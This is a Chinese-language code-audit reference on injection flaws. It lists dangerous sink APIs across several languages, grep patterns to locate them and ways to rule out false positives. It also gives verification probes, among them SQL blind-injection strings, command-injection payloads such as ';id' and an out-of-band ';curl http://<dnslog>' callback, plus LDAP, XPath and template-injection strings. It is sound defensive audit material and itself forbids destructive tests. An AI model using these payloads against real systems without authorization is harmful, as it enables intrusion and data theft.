# 第一类：注入类漏洞审计（跨语言）

注入漏洞的本质：**用户可控数据进入解释器（SQL/Shell/代码引擎/模板/LDAP/XPath）的代码上下文，而非数据上下文**。审计核心是追踪 source → sink，并确认中间没有有效的参数化/转义/白名单。各语言 sink API 不同，本文件给出通用判定 + 分语言 sink 速查；语言特性细节见对应 `lang-*.md`。

---

## 1.1 SQL 注入

### Sink 速查（按语言）

| 语言 | 危险写法（拼接） | 安全写法（参数化） |
|------|------------------|--------------------|
| PHP | `mysqli_query("...".$x)`、`$pdo->query("...$x")`、`$db->exec("...".$x)` | PDO `prepare`+`bindParam`/`execute([$x])` |
| Python | `cursor.execute("... %s" % x)`、f-string、`.format()` 拼 SQL | `cursor.execute("...?/%s", (x,))`、SQLAlchemy `text().bindparams`、ORM 参数 |
| Go | `db.Query("... "+x)`、`fmt.Sprintf` 拼 SQL | `db.Query("... WHERE a=?", x)`、`sqlx`/`squirrel` 占位符 |
| .NET(C#) | `new SqlCommand("..."+x)`、字符串插值 `$"...{x}"` | `SqlParameter`/`cmd.Parameters.AddWithValue`、EF LINQ/`FromSqlInterpolated` |
| C/C++ | 拼接后传 `sqlite3_exec`/`mysql_query` | `sqlite3_prepare_v2`+`bind`、预编译 API |
| Rust | `format!("... {}", x)` 传 `query` | `sqlx::query!`/`query("...").bind(x)`、`diesel` |

### 通用审计动作
```
grep -nE '(query|exec|execute|prepare|Query|Exec)\s*\(' 
grep -nE '"(SELECT|INSERT|UPDATE|DELETE|select|insert|update|delete)[^"]*"\s*[\+\.%]'   # 字符串拼接 SQL
grep -nE 'Sprintf|format!|\.format\(|f"|f'"'"'|String\.Format|\$"'                        # 格式化拼 SQL
```
对每处：回溯拼接的变量是否来自外部 source 且无参数化/白名单。

### 重点：ORM 与"半安全"用法
- ORM 的原生 SQL 出口（`whereRaw`/`DB::raw`(Laravel)、`extra()`/`raw()`(Django)、`FromSqlRaw`(EF)、`db.Raw`(GORM)）仍可注入。
- **排序字段/表名/列名**无法参数化，必须白名单映射，不能直接拼用户输入。
- `LIKE '%{kw}%'`、`IN (...)` 列表拼接是高频点。

### 误报排除
- 参数已走预处理/占位符 → 安全。
- `${}`/拼接值经过严格白名单（枚举/映射）→ 已缓解。
- ORM 派生查询（Django `filter()`、EF LINQ、GORM 链式）自动参数化 → 安全。

### 验证要点（详见 08）
- 布尔盲注：`?id=1 AND 1=1` vs `?id=1 AND 1=2` 响应差异。
- 时间盲注：MySQL `SLEEP(5)`、MSSQL `WAITFOR DELAY`、PG `pg_sleep(5)`、SQLite 无 sleep 用重计算。
- 报错/联合**只读读数**：读 `database()`/`user()`/`version()` 等元数据证明危害。
- **禁止** `UPDATE`/`DELETE`/`DROP`/`INSERT` 或批量拖取业务表明文。

---

## 1.2 命令注入 / 命令执行

### Sink 速查（按语言）

| 语言 | 危险 sink | 备注 |
|------|-----------|------|
| PHP | `system`/`exec`/`shell_exec`/`passthru`/`popen`/`proc_open`/`` `` `` 反引号/`pcntl_exec` | 反引号即 shell_exec |
| Python | `os.system`/`os.popen`/`subprocess.*(shell=True)`/`commands.*`/`Popen(cmd_str)` | `shell=True` + 字符串是核心 |
| Go | `exec.Command("sh","-c",userInput)`/`exec.CommandContext` | 直接 `exec.Command(bin, args...)` 不过 shell 较安全，但拼进 `sh -c` 危险 |
| .NET(C#) | `Process.Start(...)`、`ProcessStartInfo{FileName, Arguments}`、`cmd.exe /c` | `UseShellExecute` + 拼接参数 |
| C/C++ | `system`/`popen`/`execl`/`execlp`/`execvp`(shell wrapper)/`ShellExecute`/`CreateProcess`(cmd.exe) | `system`/`popen` 走 `/bin/sh -c` |
| Rust | `Command::new("sh").arg("-c").arg(userInput)`、`std::process::Command` | 直接 `Command::new(bin).args()` 不过 shell 较安全 |

### 通用审计动作
```
grep -nE 'system|popen|shell_exec|passthru|proc_open|Runtime|exec\.Command|subprocess|os\.system|Process\.Start|Command::new|CreateProcess|ShellExecute|execl|execvp'
```
对每处：
1. 参数是否含用户输入拼接。
2. 重点看 `sh -c` / `cmd /c` / `bash -c` 模式——即便用数组传参，最后一个元素拼了用户输入仍可注入（`;`、`|`、`&&`、`$()`、反引号、换行、`%0a`）。
3. 即使用参数数组，把用户输入作为某参数仍可能造成**参数注入**（`tar`/`ffmpeg`/`git`/`find -exec` 的危险参数）。

### 误报排除
- 命令与参数完全硬编码常量，无用户输入 → 安全。
- 用户输入经严格白名单（`^[a-zA-Z0-9_]+$`）→ 缓解。
- 直接用 arg 数组且不经 shell、用户输入仅作为**数据参数**且目标程序无危险参数 → 视上下文降级。
- 注意：`replace(";","")` 之类黑名单**不可靠**。

### 验证（无损）
- 回显型：`;id` / `&&whoami` / `| ipconfig`。
- 无回显：DNSLog/HTTP 外带 `;curl http://<dnslog>` 或 `;nslookup <dnslog>`。
- 时间型：`;sleep 5`（*nix）/ `& timeout 5`（Win）。
- **严禁**破坏性命令（`rm`、`shutdown`、`mkfs`、fork bomb）。

---

## 1.3 代码执行 / 动态求值（各语言特性重灾区）

用户输入进入语言的动态执行/求值接口，直接 RCE。**各语言细节见对应 `lang-*.md`**，此处汇总 sink：

| 语言 | 危险 sink | 说明 |
|------|-----------|------|
| PHP | `eval`、`assert`(旧)、`create_function`、`preg_replace('/e')`、`call_user_func($_GET)`、动态函数 `$fn()`、`include`/`require`(见 LFI/RFI) | `/e` 修饰符与可变函数是经典 |
| Python | `eval`、`exec`、`compile`、`__import__`、`pickle.loads`、`getattr` 链、`input()`(py2) | 见 lang-python |
| .NET | `CSharpScript.EvaluateAsync`、`CodeDomProvider`、`Assembly.Load`+反射、Razor 运行时编译、`DataBinder.Eval` | |
| Go | 无内置 eval；`text/template` 可执行方法、插件 `plugin.Open`、`go/ast`+解释器库、反射调用 | 见 lang-go |
| Ruby/JS(如混入) | `eval`/`instance_eval`；`Function()`/`vm` | 若项目含 |
| C/C++ | 无动态 eval；但脚本嵌入（Lua/JS 引擎）、`dlopen` 用户控制库名 | |
| Rust | 无内置 eval；嵌入脚本引擎（rhai/mlua）用户可控脚本、`libloading` 动态库 | |

### 通用审计动作
```
grep -nE '\beval\b|\bexec\b|assert\(|create_function|preg_replace\([^)]*/e|call_user_func|CSharpScript|Assembly\.Load|CodeDomProvider|__import__|compile\(|plugin\.Open|dlopen|libloading'
```

### 验证（无损）
- 先用算术探测确认执行：注入 `7*7` 相关表达式看是否返回 `49`。
- 确认后用只读探测（读环境变量/主机名），**不**执行破坏性命令；RCE 证明用 `id`/`whoami` 回显或 DNSLog 回连即可。

---

## 1.4 模板注入 (SSTI)

用户控制模板内容/表达式/模板名，触发服务端模板引擎执行。

| 语言/引擎 | 危险点 | 探针 |
|-----------|--------|------|
| Python Jinja2 | `Template(user_input).render()`、`render_template_string(user_input)` | `{{7*7}}` → 49；`{{config}}`、`{{''.__class__...}}` |
| Python Mako/Tornado | `Template(user_input)` | `${7*7}` |
| PHP Twig/Smarty/Blade | 用户控制模板字符串或 `{{}}`/`{if}` 注入 | `{{7*7}}`、`{php}` |
| Go | `text/template` 用户控制模板文本（`html/template` 也不防 SSTI，只防 XSS） | `{{.}}`、调用可用方法 |
| .NET | Razor 运行时编译用户模板、`RazorEngine`、DotLiquid、Scriban | `@(7*7)`、`{{7*7}}` |
| Rust | Tera/Askama/handlebars 用户控制模板 | `{{7*7}}` |

### 审计动作
```
grep -nE 'render_template_string|Template\(|from_string|RazorEngine|Scriban|DotLiquid|Tera|Handlebars|new Template|\.render\('
```
误报排除：用户仅控制**模型数据**（变量值）、模板文件与表达式由服务端固定，且引擎默认转义 → 非 SSTI（但可能仍是 XSS，见 04）。

---

## 1.5 LDAP / XPath / NoSQL / 表达式注入

### LDAP 注入
- Sink：拼接 LDAP filter（`(uid=`+user+`)`）传给目录搜索 API（PHP `ldap_search`、Python `ldap3`、.NET `DirectorySearcher`、Go `go-ldap`）。
- 攻击：注入 `*`、`)(uid=*)`、`*)(|(objectClass=*)` 实现认证绕过/枚举。
- 安全：用库的转义函数或参数化 filter builder。

### XPath 注入
- Sink：拼接 XPath 表达式（`//user[name='`+name+`']`）。
- 攻击：`' or '1'='1`。安全：变量绑定。

### NoSQL 注入（MongoDB 等）
- Sink：接收任意对象/JSON 作查询条件，未限制操作符（`$ne`/`$gt`/`$where`/`$regex`）。
- PHP：`$collection->find(['user'=>$_GET['u']])` 若 `$_GET['u']` 为数组 `{"$ne":null}`。
- Node/Python：直接把请求 JSON 作查询条件。
- 审计：查是否允许 `$` 开头操作符或数组/对象条件透传。

### 表达式注入
- .NET：`DataBinder.Eval`、绑定表达式；Java SpEL/OGNL（若混入）；各语言的表达式引擎（`expr`、`cel-go`、`aviator` 等）用户可控。
- 审计：定位表达式引擎的求值入口，看表达式文本是否用户可控。

### 通用审计动作
```
grep -nE 'ldap_search|DirectorySearcher|ldap3|XPath|evaluate\(|selectNodes|\$where|\$regex|\$ne|\$gt|DataBinder\.Eval|cel|expr\.'
```

---

## 1.6 SSTI/eval 之外的"间接注入"提醒

- **日志注入 / Log4Shell 式**：用户可控数据进日志，在受影响日志组件上可 JNDI RCE 或 CRLF 日志伪造（Java 特有 Log4Shell；其他语言主要是日志伪造/CRLF，见 04）。
- **反序列化触发的注入**：见 04/07 与各 `lang-*.md` 的 POP 链/gadget。
- **二次注入**：DB/缓存/文件读出的数据再次拼接进 sink。

---

## 本类输出要求
对每个发现，记录：source（哪个参数/字段/文件/网络数据）→ 经过哪些函数 → sink（具体 API + `文件:行号` + **语言**）→ 是否参数化/转义/白名单/沙箱 → 置信度。SQL 注入区分"字符串拼接 / 格式化 / ORM 原生出口"三种成因；代码执行、模板、脚本类必须写清执行上下文与可达前提，并指明所属语言。
